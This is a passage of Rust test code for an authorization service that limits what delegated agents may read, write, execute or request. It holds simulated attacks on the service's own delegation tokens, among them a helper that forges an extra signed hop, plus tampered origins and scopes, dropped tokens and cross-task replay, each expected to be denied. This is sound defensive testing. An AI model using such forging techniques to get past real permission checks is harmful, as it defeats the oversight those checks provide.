fn write_proj_file(home: &Path, name: &str, content: &str) -> AnyResult<PathBuf> {
    let proj = home.join("proj");
    fs::create_dir_all(&proj)?;
    let path = proj.join(name);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
    }
    fs::write(&path, content)?;
    Ok(path)
}

fn mitm_config_for_hosts(hosts: &[&str]) -> MitmConfig {
    MitmConfig {
        dns_overrides: hosts
            .iter()
            .map(|h| ((*h).to_owned(), IpAddr::V4(Ipv4Addr::LOCALHOST)))
            .collect(),
        ..MitmConfig::default()
    }
}

fn make_node_config(
    pdp_url: &str,
    agent_id: &str,
    eff_group: &str,
    home: &Path,
    egress: Option<MitmConfig>,
    auth_token: Option<&str>,
) -> NodeConfig {
    let mut cfg = NodeConfig::new(pdp_url, agent_id);
    cfg.group_id = eff_group.to_owned();
    cfg.home = Some(home.to_path_buf());
    cfg.binds = vec![(home.to_path_buf(), home.to_string_lossy().into_owned())];
    cfg.egress = egress;
    cfg.auth_token = auth_token.map(str::to_owned);
    cfg.strict_record = true;
    cfg
}

fn make_client(pdp_url: &str, auth_token: Option<&str>) -> AnyResult<PdpClient> {
    let mut cfg = PdpClientConfig::new(pdp_url);
    cfg.timeout = Duration::from_secs(5);
    cfg.strict_record = true;
    cfg.auth_token = auth_token.map(str::to_owned);
    Ok(PdpClient::new(cfg)?)
}

fn fs_read_ev(agent: &str, group: &str, kind: &str, req_id: &str, path: &str, op: &str) -> Event {
    let outputs = [("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_READ,
        kind,
        req_id,
        &[
            ("path", Value::String(path.to_owned())),
            ("operation", entity_value(FS_READ_OPERATION_TYPE, op)),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

fn fs_write_ev(agent: &str, group: &str, kind: &str, req_id: &str, path: &str) -> Event {
    fs_write_op_ev(agent, group, kind, req_id, path, "write_content")
}

fn fs_write_op_ev(
    agent: &str,
    group: &str,
    kind: &str,
    req_id: &str,
    path: &str,
    op: &str,
) -> Event {
    let outputs = [("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_WRITE,
        kind,
        req_id,
        &[
            ("path", Value::String(path.to_owned())),
            ("operation", entity_value(FS_WRITE_OPERATION_TYPE, op)),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

fn fs_move_ev(agent: &str, group: &str, kind: &str, req_id: &str, path: &str) -> Event {
    let outputs = [("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_MOVE,
        kind,
        req_id,
        &[
            ("path", Value::String(path.to_owned())),
            ("operation", entity_value(FS_MOVE_OPERATION_TYPE, "rename")),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

fn fs_delete_ev(agent: &str, group: &str, kind: &str, req_id: &str, path: &str) -> Event {
    let outputs = [("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_DELETE,
        kind,
        req_id,
        &[
            ("path", Value::String(path.to_owned())),
            (
                "operation",
                entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
            ),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

fn shell_exec_ev(agent: &str, group: &str, kind: &str, req_id: &str, cmd: &str) -> Event {
    let outputs = [("status", Value::Int(0))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_SHELL_EXEC,
        kind,
        req_id,
        &[
            ("command", Value::String(cmd.to_owned())),
            ("program", Value::String("echo".to_owned())),
            ("arg1", Value::String("ok".to_owned())),
            ("arg_count", Value::Int(1)),
            ("cwd", Value::String("~".to_owned())),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

#[allow(clippy::too_many_arguments)]
fn http_ev(
    agent: &str,
    group: &str,
    kind: &str,
    req_id: &str,
    host: &str,
    port: i64,
    method: &str,
    path: &str,
) -> Event {
    let outputs = [("status", Value::Int(200))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_HTTP_REQUEST,
        kind,
        req_id,
        &[
            ("host", Value::String(host.to_owned())),
            ("port", Value::Int(port)),
            ("method", Value::String(method.to_owned())),
            ("path", Value::String(path.to_owned())),
            ("body_bytes", Value::Int(64)),
            ("intercepted", Value::Bool(true)),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

fn handoff_ev(
    from_agent: &str,
    from_group: &str,
    to_agent: &str,
    to_group: &str,
    task_id: &str,
    kind: &str,
    req_id: &str,
) -> Event {
    build_event(
        &NodeIdentity::new(from_agent, from_group),
        ACTION_AGENT_HANDOFF,
        kind,
        req_id,
        &[
            ("from_agent", Value::String(from_agent.to_owned())),
            ("to_agent", Value::String(to_agent.to_owned())),
            ("to_group", Value::String(to_group.to_owned())),
            ("task_id", Value::String(task_id.to_owned())),
        ],
        None,
    )
}

#[allow(clippy::too_many_arguments)]
fn message_ev(
    from_agent: &str,
    from_group: &str,
    to_agent: &str,
    to_group: &str,
    task_id: &str,
    msg_id: &str,
    channel: Option<&str>,
    kind: &str,
    req_id: &str,
) -> Event {
    let mut fields = vec![
        ("from_agent", Value::String(from_agent.to_owned())),
        ("to_agent", Value::String(to_agent.to_owned())),
        ("to_group", Value::String(to_group.to_owned())),
        ("task_id", Value::String(task_id.to_owned())),
        ("message_id", Value::String(msg_id.to_owned())),
    ];
    if let Some(ch) = channel {
        fields.push(("channel", Value::String(ch.to_owned())));
    }
    build_event(
        &NodeIdentity::new(from_agent, from_group),
        ACTION_AGENT_MESSAGE,
        kind,
        req_id,
        &fields,
        None,
    )
}

fn decode_hex_bytes(s: &str) -> AnyResult<Vec<u8>> {
    Ok(hex::decode(s)?)
}

fn hmac_sha256_hex(key: &[u8], msg: &[u8]) -> AnyResult<String> {
    const BLOCK_SIZE: usize = 64;
    let key_bytes = if key.len() > BLOCK_SIZE {
        decode_hex_bytes(&sha256_hex(key))?
    } else {
        key.to_vec()
    };
    let mut k_block = [0u8; BLOCK_SIZE];
    k_block[..key_bytes.len()].copy_from_slice(&key_bytes);

    let mut inner = Vec::with_capacity(BLOCK_SIZE + msg.len());
    for b in k_block {
        inner.push(b ^ 0x36);
    }
    inner.extend_from_slice(msg);
    let inner_hash = decode_hex_bytes(&sha256_hex(&inner))?;

    let mut outer = Vec::with_capacity(BLOCK_SIZE + inner_hash.len());
    for b in k_block {
        outer.push(b ^ 0x5c);
    }
    outer.extend_from_slice(&inner_hash);
    Ok(sha256_hex(&outer))
}

fn forge_chain_append(
    token: &DelegationToken,
    caveat: DelegationCaveat,
) -> AnyResult<DelegationToken> {
    let prev_sig = decode_hex_bytes(&token.signature)?;
    let mut msg = Vec::new();
    let put_str = |buf: &mut Vec<u8>, s: &str| -> AnyResult<()> {
        let len = u32::try_from(s.len())?;
        buf.extend_from_slice(&len.to_be_bytes());
        buf.extend_from_slice(s.as_bytes());
        Ok(())
    };
    put_str(&mut msg, &caveat.to_agent)?;
    put_str(&mut msg, &caveat.to_group)?;
    let count = u32::try_from(caveat.scopes.len())?;
    msg.extend_from_slice(&count.to_be_bytes());
    for scope in &caveat.scopes {
        put_str(&mut msg, scope)?;
    }
    msg.extend_from_slice(&caveat.expires_at_ns.to_be_bytes());
    msg.push(u8::from(caveat.redelegate));
    msg.push(u8::from(caveat.cross_group_allowed));

    let next_sig = hmac_sha256_hex(&prev_sig, &msg)?;
    let mut forged = token.clone();
    forged.caveats.push(caveat);
    forged.signature = next_sig;
    Ok(forged)
}

fn corrupt_marker_in_file(path: &Path, needle: &[u8]) -> AnyResult<usize> {
    let mut bytes = fs::read(path)?;
    let mut patched = 0usize;
    let mut idx = 0usize;
    while idx + needle.len() <= bytes.len() {
        if &bytes[idx..idx + needle.len()] == needle {
            bytes[idx] = b'X';
            patched += 1;
            idx += needle.len();
        } else {
            idx += 1;
        }
    }
    if patched > 0 {
        fs::write(path, bytes)?;
    }
    Ok(patched)
}

#[allow(clippy::too_many_arguments)]
async fn mitm_http_step(
    ctx: &CaseCtx,
    srv: &ObservedServer,
    upstream: &UpstreamHttp,
    node: &DistributedBoxNode,
    step_idx: usize,
    is_attack: bool,
    actor: &str,
    logical_group: &str,
    is_clean_sibling: bool,
    method: &str,
    url: &str,
    body: &'static str,
    expected_decision: &'static str,
    expected_rules: &[&str],
    total_principals: usize,
    notes: &str,
) -> AnyResult<EffectRow> {
    let cursor = srv.observer.cursor();
    let hits_before = upstream.hit_count();
    let http = node.egress_http_client()?;
    let req = if method == "GET" {
        http.get(url)
    } else if method == "PUT" {
        http.put(url).body(body)
    } else {
        http.post(url).body(body)
    };
    let send_res = req.send().await;
    let (http_status, actual_decision) = match send_res {
        Ok(resp) => {
            let st = resp.status().as_u16();
            let _ = resp.bytes().await;
            if (200..300).contains(&st) {
                (st, "allow")
            } else if st == 403 {
                (st, "deny")
            } else {
                (st, "error")
            }
        }
        Err(_) => (0, "error"),
    };
    // Allow synchronous record_outcome on egress worker to settle if allowed.
    if actual_decision == "allow" {
        for _ in 0..20 {
            if srv.observer.since(cursor).1 > 0 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
    }
    let (decs, recs) = srv.observer.since(cursor);
    let side_effect_observed = upstream.hit_count() > hits_before;
    let (matched_rules, err_code) = match actual_decision {
        "deny" => {
            if let Some(d) = decs
                .iter()
                .rev()
                .find(|d| d.decision == Some(DecisionKind::Deny))
            {
                (d.matched_rules.clone(), d.error_code.clone())
            } else {
                (Vec::new(), None)
            }
        }
        "allow" => {
            if let Some(d) = decs
                .iter()
                .rev()
                .find(|d| d.decision == Some(DecisionKind::Allow))
            {
                (d.matched_rules.clone(), None)
            } else {
                (Vec::new(), None)
            }
        }
        _ => {
            let code = decs
                .iter()
                .rev()
                .find_map(|d| d.error_code.clone())
                .or_else(|| Some("TRANSPORT_OR_GATEWAY_ERROR".to_owned()));
            (Vec::new(), code)
        }
    };
    let outcome_recorded = actual_decision == "allow" && recs > 0;
    let tainted = ctx.tainted_count(&srv.service);
    Ok(ctx.make_row(
        step_idx,
        is_attack,
        ACTION_HTTP_REQUEST,
        actor,
        logical_group,
        is_clean_sibling,
        expected_decision,
        actual_decision,
        expected_rules,
        matched_rules,
        http_status,
        err_code,
        side_effect_observed,
        outcome_recorded,
        tainted,
        total_principals,
        notes,
        None,
        true,
        "node_pep",
    ))
}

#[allow(clippy::too_many_arguments)]
async fn shell_observed_step<F>(
    ctx: &CaseCtx,
    srv: &ObservedServer,
    node: &DistributedBoxNode,
    step_idx: usize,
    action: &'static str,
    actor: &str,
    logical_group: &str,
    cmd: &str,
    expected_rules: &[&str],
    total_principals: usize,
    notes: &str,
    observe_side_effect: F,
) -> AnyResult<EffectRow>
where
    F: FnOnce(&str, i32) -> bool,
{
    let cursor = srv.observer.cursor();
    let out = node.run_shell(cmd).await?;
    let (decs, recs) = srv.observer.since(cursor);
    let any_deny = decs.iter().any(|d| d.decision == Some(DecisionKind::Deny));
    let any_err = decs.iter().any(|d| d.decision.is_none());
    let actual_decision = if out.status == 0 && !any_deny && !any_err {
        "allow"
    } else if any_deny {
        "deny"
    } else {
        "error"
    };
    let matched_rules: Vec<String> = decs
        .iter()
        .flat_map(|d| d.matched_rules.iter().cloned())
        .collect();
    let err_code = if actual_decision == "allow" {
        None
    } else {
        decs.iter()
            .rev()
            .find_map(|d| d.error_code.clone())
            .or_else(|| (actual_decision == "error").then(|| "SHELL_EXEC_ERROR".to_owned()))
    };
    let http_status = if actual_decision == "allow" {
        200
    } else {
        decs.iter()
            .rev()
            .find(|d| d.decision != Some(DecisionKind::Allow))
            .map_or(0, |d| d.status)
    };
    let side_effect_observed = observe_side_effect(&out.stdout, out.status);
    let outcome_recorded = actual_decision == "allow" && recs > 0;
    Ok(ctx.make_row(
        step_idx,
        false,
        action,
        actor,
        logical_group,
        false,
        "allow",
        actual_decision,
        expected_rules,
        matched_rules,
        http_status,
        err_code,
        side_effect_observed,
        outcome_recorded,
        ctx.tainted_count(&srv.service),
        total_principals,
        notes,
        None,
        true,
        "node_pep",
    ))
}

#[allow(clippy::too_many_arguments)]
fn issue_root_if_sec(
    ctx: &CaseCtx,
    svc: &PdpService,
    origin: &str,
    task_id: &str,
    to_agent: &str,
    to_group: &str,
    scopes: &[&str],
    max_hops: u8,
    max_fanout: u32,
    max_total: u32,
    redelegate: bool,
    cross_group_allowed: bool,
    clearance: &[&str],
) -> AnyResult<Option<(String, i64)>> {
    if !ctx.baseline.has_security() {
        return Ok(None);
    }
    let resp = svc.issue_delegation_root(IssueDelegationRequest {
        origin: origin.to_owned(),
        origin_group: None,
        task_id: task_id.to_owned(),
        to_agent: to_agent.to_owned(),
        to_group: to_group.to_owned(),
        scopes: scopes.iter().map(|s| (*s).to_owned()).collect(),
        max_hops,
        max_fanout,
        max_total,
        ttl_secs: 600,
        redelegate,
        cross_group_allowed,
        clearance: clearance.iter().map(|s| (*s).to_owned()).collect(),
    })?;
    Ok(Some((resp.token, resp.expires_at_ns)))
}

fn env_with_tok(tok: Option<&str>, task_id: Option<&str>) -> Option<RequestEnvelope> {
    if tok.is_none() && task_id.is_none() {
        return None;
    }
    Some(RequestEnvelope {
        delegation_permit: tok.map(str::to_owned),
        task_id: task_id.map(str::to_owned),
        ..Default::default()
    })
}

// ---------------------------------------------------------------------------
// Family 1: Delegation (D1 - D14)
// ---------------------------------------------------------------------------

fn case_d1(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let enc_c = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d1",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**", "http:request:host=*.example.com"],
        3,
        4,
        8,
        true,
        true,
        &[],
    )? {
        let tok_b = DelegationToken::decode(&tok_a_raw)?.attenuate(DelegationCaveat {
            to_agent: "agent-b".to_owned(),
            to_group: "group-h".to_owned(),
            scopes: vec!["fs:read:path=~/proj/sub/**".to_owned()],
            expires_at_ns: exp - 10,
            redelegate: true,
            cross_group_allowed: true,
        })?;
        let tok_c = tok_b.attenuate(DelegationCaveat {
            to_agent: "agent-c".to_owned(),
            to_group: "group-i".to_owned(),
            scopes: vec!["fs:read:path=~/proj/sub/report.txt".to_owned()],
            expires_at_ns: exp - 20,
            redelegate: false,
            cross_group_allowed: false,
        })?;
        Some(tok_c.encode()?)
    } else {
        None
    };
    let env = env_with_tok(enc_c.as_deref(), Some("task-d1"));
    let g_c = ctx.baseline.eff_group("agent-c", "group-i");

    // Step 0: in-scope read allowed
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        false,
        ACTION_FS_READ,
        "agent-c",
        "group-i",
        false,
        fs_read_ev(
            "agent-c",
            &g_c,
            KIND_REQUEST,
            "d1-0",
            "~/proj/sub/report.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-c",
            &g_c,
            KIND_RESPONSE,
            "d1-0",
            "~/proj/sub/report.txt",
            "read_content",
        )),
        env.as_ref(),
        "allow",
        &["fs_read"],
        3,
        "in-scope 3-hop read",
    )?);
    // Step 1: out-of-scope shell:exec denied
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_SHELL_EXEC,
        "agent-c",
        "group-i",
        false,
        shell_exec_ev("agent-c", &g_c, KIND_REQUEST, "d1-1", "echo escalate"),
        Some(shell_exec_ev(
            "agent-c",
            &g_c,
            KIND_RESPONSE,
            "d1-1",
            "echo escalate",
        )),
        env.as_ref(),
        "deny",
        &["delegation_out_of_scope", "delegation_enforcement"],
        3,
        "out-of-scope shell:exec on 3-hop chain",
    )?);
    // Step 2: out-of-scope sibling file denied
    rows.push(ctx.decide_exec_step(
        &svc,
        2,
        true,
        ACTION_FS_READ,
        "agent-c",
        "group-i",
        false,
        fs_read_ev(
            "agent-c",
            &g_c,
            KIND_REQUEST,
            "d1-2",
            "~/proj/sub/other.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-c",
            &g_c,
            KIND_RESPONSE,
            "d1-2",
            "~/proj/sub/other.txt",
            "read_content",
        )),
        env.as_ref(),
        "deny",
        &["delegation_out_of_scope", "delegation_enforcement"],
        3,
        "out-of-scope file read narrowed out at hop 3",
    )?);
    Ok(rows)
}

fn case_d2(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    // Step 0: exceed max_hops=2 via forged hop 3
    let forged_hop3 = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d2-cap",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        2,
        4,
        8,
        true,
        true,
        &[],
    )? {
        let hop2 = DelegationToken::decode(&tok_a_raw)?.attenuate(DelegationCaveat {
            to_agent: "agent-b".to_owned(),
            to_group: "group-h".to_owned(),
            scopes: vec!["fs:read:path=~/proj/**".to_owned()],
            expires_at_ns: exp,
            redelegate: true,
            cross_group_allowed: true,
        })?;
        let hop3 = forge_chain_append(
            &hop2,
            DelegationCaveat {
                to_agent: "agent-c".to_owned(),
                to_group: "group-i".to_owned(),
                scopes: vec!["fs:read:path=~/proj/readme.md".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            },
        )?;
        Some(hop3.encode()?)
    } else {
        None
    };
    let g_c = ctx.baseline.eff_group("agent-c", "group-i");
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-c",
        "group-i",
        false,
        fs_read_ev(
            "agent-c",
            &g_c,
            KIND_REQUEST,
            "d2-0",
            "~/proj/readme.md",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-c",
            &g_c,
            KIND_RESPONSE,
            "d2-0",
            "~/proj/readme.md",
            "read_content",
        )),
        env_with_tok(forged_hop3.as_deref(), Some("task-d2-cap")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        4,
        "forged hop 3 exceeds max_hops=2",
    )?);

    // Step 1: 4-hop chain with max_hops=4 violates Cedar policy max_delegation_depth (> 3)
    let hop4_enc = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d2-pol",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        4,
        4,
        8,
        true,
        true,
        &[],
    )? {
        let tok_d = DelegationToken::decode(&tok_a_raw)?
            .attenuate(DelegationCaveat {
                to_agent: "agent-b".to_owned(),
                to_group: "group-h".to_owned(),
                scopes: vec!["fs:read:path=~/proj/**".to_owned()],
                expires_at_ns: exp,
                redelegate: true,
                cross_group_allowed: true,
            })?
            .attenuate(DelegationCaveat {
                to_agent: "agent-c".to_owned(),
                to_group: "group-i".to_owned(),
                scopes: vec!["fs:read:path=~/proj/**".to_owned()],
                expires_at_ns: exp,
                redelegate: true,
                cross_group_allowed: true,
            })?
            .attenuate(DelegationCaveat {
                to_agent: "agent-d".to_owned(),
                to_group: "group-j".to_owned(),
                scopes: vec!["fs:read:path=~/proj/readme.md".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            })?;
        Some(tok_d.encode()?)
    } else {
        None
    };
    let g_d = ctx.baseline.eff_group("agent-d", "group-j");
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_FS_READ,
        "agent-d",
        "group-j",
        false,
        fs_read_ev(
            "agent-d",
            &g_d,
            KIND_REQUEST,
            "d2-1",
            "~/proj/readme.md",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-d",
            &g_d,
            KIND_RESPONSE,
            "d2-1",
            "~/proj/readme.md",
            "read_content",
        )),
        env_with_tok(hop4_enc.as_deref(), Some("task-d2-pol")).as_ref(),
        "deny",
        &["max_delegation_depth"],
        4,
        "4-hop chain rejected by max_delegation_depth policy",
    )?);
    Ok(rows)
}

fn case_d3(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let (bad_origin_enc, bad_scope_enc, valid_c_enc) = if let Some((tok_a_raw, exp)) =
        issue_root_if_sec(
            ctx,
            &svc,
            "user-alice",
            "task-d3",
            "agent-a",
            "group-g",
            &["fs:read:path=~/proj/**"],
            3,
            4,
            8,
            true,
            true,
            &[],
        )? {
        let tok_c = DelegationToken::decode(&tok_a_raw)?
            .attenuate(DelegationCaveat {
                to_agent: "agent-b".to_owned(),
                to_group: "group-h".to_owned(),
                scopes: vec!["fs:read:path=~/proj/sub/**".to_owned()],
                expires_at_ns: exp,
                redelegate: true,
                cross_group_allowed: true,
            })?
            .attenuate(DelegationCaveat {
                to_agent: "agent-c".to_owned(),
                to_group: "group-i".to_owned(),
                scopes: vec!["fs:read:path=~/proj/sub/report.txt".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            })?;
        let mut bad_origin = tok_c.clone();
        bad_origin.origin = "user-root-admin".to_owned();
        let mut bad_scope = tok_c.clone();
        bad_scope.caveats[2].scopes = vec!["*".to_owned()];
        (
            Some(bad_origin.encode()?),
            Some(bad_scope.encode()?),
            Some(tok_c.encode()?),
        )
    } else {
        (None, None, None)
    };
    let g_c = ctx.baseline.eff_group("agent-c", "group-i");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");

    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-c",
        "group-i",
        false,
        fs_read_ev(
            "agent-c",
            &g_c,
            KIND_REQUEST,
            "d3-0",
            "~/proj/sub/report.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-c",
            &g_c,
            KIND_RESPONSE,
            "d3-0",
            "~/proj/sub/report.txt",
            "read_content",
        )),
        env_with_tok(bad_origin_enc.as_deref(), Some("task-d3")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        3,
        "tampered origin breaks chained HMAC",
    )?);
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_FS_READ,
        "agent-c",
        "group-i",
        false,
        fs_read_ev(
            "agent-c",
            &g_c,
            KIND_REQUEST,
            "d3-1",
            "~/proj/sub/report.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-c",
            &g_c,
            KIND_RESPONSE,
            "d3-1",
            "~/proj/sub/report.txt",
            "read_content",
        )),
        env_with_tok(bad_scope_enc.as_deref(), Some("task-d3")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        3,
        "tampered caveat scopes breaks chained HMAC",
    )?);
    rows.push(ctx.decide_exec_step(
        &svc,
        2,
        true,
        ACTION_FS_READ,
        "agent-b",
        "group-h",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "d3-2",
            "~/proj/sub/report.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d3-2",
            "~/proj/sub/report.txt",
            "read_content",
        )),
        env_with_tok(valid_c_enc.as_deref(), Some("task-d3")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        3,
        "tail binding mismatch: agent-b presents agent-c token",
    )?);
    Ok(rows)
}

fn case_d4(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");

    if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d4",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        2,
        2,
        4,
        true,
        true,
        &[],
    )? {
        let child_b = DelegationToken::decode(&tok_a_raw)?
            .attenuate(DelegationCaveat {
                to_agent: "agent-b".to_owned(),
                to_group: "group-h".to_owned(),
                scopes: vec!["fs:read:path=~/proj/public.txt".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            })?
            .encode()?;
        let ho_env = RequestEnvelope {
            delegation_permit: Some(child_b),
            task_id: Some("task-d4".to_owned()),
            ..Default::default()
        };
        let bound_a = NodeIdentity::new("agent-a", &g_a);
        let ho = svc.decide_with_envelope(
            handoff_ev(
                "agent-a",
                &g_a,
                "agent-b",
                &g_b,
                "task-d4",
                KIND_REQUEST,
                "d4-ho",
            ),
            Some(&ho_env),
            Some(&bound_a),
        )?;
        if ho.decision == DecisionKind::Allow {
            let _ = svc.record_with_envelope(
                handoff_ev(
                    "agent-a",
                    &g_a,
                    "agent-b",
                    &g_b,
                    "task-d4",
                    KIND_RESPONSE,
                    "d4-ho",
                ),
                Some(&ho_env),
                Some(&bound_a),
            );
        }
    }

    // Step 0: Hop-1 agent-a drops root token and directly calls shell:exec
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_SHELL_EXEC,
        "agent-a",
        "group-g",
        false,
        shell_exec_ev("agent-a", &g_a, KIND_REQUEST, "d4-0", "echo drop-root"),
        Some(shell_exec_ev(
            "agent-a",
            &g_a,
            KIND_RESPONSE,
            "d4-0",
            "echo drop-root",
        )),
        None,
        "deny",
        &["delegation_out_of_scope", "delegation_enforcement"],
        2,
        "A-T1 truncation: hop-1 agent drops root token",
    )?);
    // Step 1: Handoff callee agent-b drops child token and directly calls shell:exec
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_SHELL_EXEC,
        "agent-b",
        "group-h",
        false,
        shell_exec_ev("agent-b", &g_b, KIND_REQUEST, "d4-1", "echo drop-child"),
        Some(shell_exec_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d4-1",
            "echo drop-child",
        )),
        None,
        "deny",
        &["delegation_out_of_scope", "delegation_enforcement"],
        2,
        "A-T1 truncation: handoff callee drops child token",
    )?);
    Ok(rows)
}

fn case_d5(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let g_svc = ctx.baseline.eff_group("agent-svc", "group-svc");

    // Step 0: non-ambient service agent calls fs:read without delegation token -> denied except B0/B1/B2a
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-svc",
        "group-svc",
        false,
        fs_read_ev(
            "agent-svc",
            &g_svc,
            KIND_REQUEST,
            "d5-0",
            "~/proj/public.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-svc",
            &g_svc,
            KIND_RESPONSE,
            "d5-0",
            "~/proj/public.txt",
            "read_content",
        )),
        None,
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        1,
        "non-ambient service agent without delegation token",
    )?);

    // Step 1: same service agent presenting valid delegation token -> allowed across all baselines
    let svc_tok = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d5",
        "agent-svc",
        "group-svc",
        &["fs:read:path=~/proj/public.txt"],
        1,
        1,
        2,
        false,
        false,
        &[],
    )?
    .map(|(t, _)| t);
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        false,
        ACTION_FS_READ,
        "agent-svc",
        "group-svc",
        false,
        fs_read_ev(
            "agent-svc",
            &g_svc,
            KIND_REQUEST,
            "d5-1",
            "~/proj/public.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-svc",
            &g_svc,
            KIND_RESPONSE,
            "d5-1",
            "~/proj/public.txt",
            "read_content",
        )),
        env_with_tok(svc_tok.as_deref(), Some("task-d5")).as_ref(),
        "allow",
        &["fs_read"],
        1,
        "non-ambient service agent with valid token",
    )?);
    Ok(rows)
}

fn case_d6(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let child_tok = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d6-1",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        2,
        2,
        4,
        true,
        true,
        &[],
    )? {
        let _ = issue_root_if_sec(
            ctx,
            &svc,
            "user-alice",
            "task-d6-2",
            "agent-a",
            "group-g",
            &["fs:read:path=~/proj/**"],
            2,
            2,
            4,
            true,
            true,
            &[],
        )?;
        let c = DelegationToken::decode(&tok_a_raw)?
            .attenuate(DelegationCaveat {
                to_agent: "agent-b".to_owned(),
                to_group: "group-g".to_owned(),
                scopes: vec!["fs:read:path=~/proj/readme.md".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            })?
            .encode()?;
        Some(c)
    } else {
        None
    };
    let g_b = ctx.baseline.eff_group("agent-b", "group-g");

    // Step 0: cross-task replay (task-d6-1 token presented under task-d6-2)
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-b",
        "group-g",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "d6-0",
            "~/proj/readme.md",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d6-0",
            "~/proj/readme.md",
            "read_content",
        )),
        env_with_tok(child_tok.as_deref(), Some("task-d6-2")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        2,
        "cross-task token/envelope task_id mismatch",
    )?);

    if ctx.baseline.has_security() {
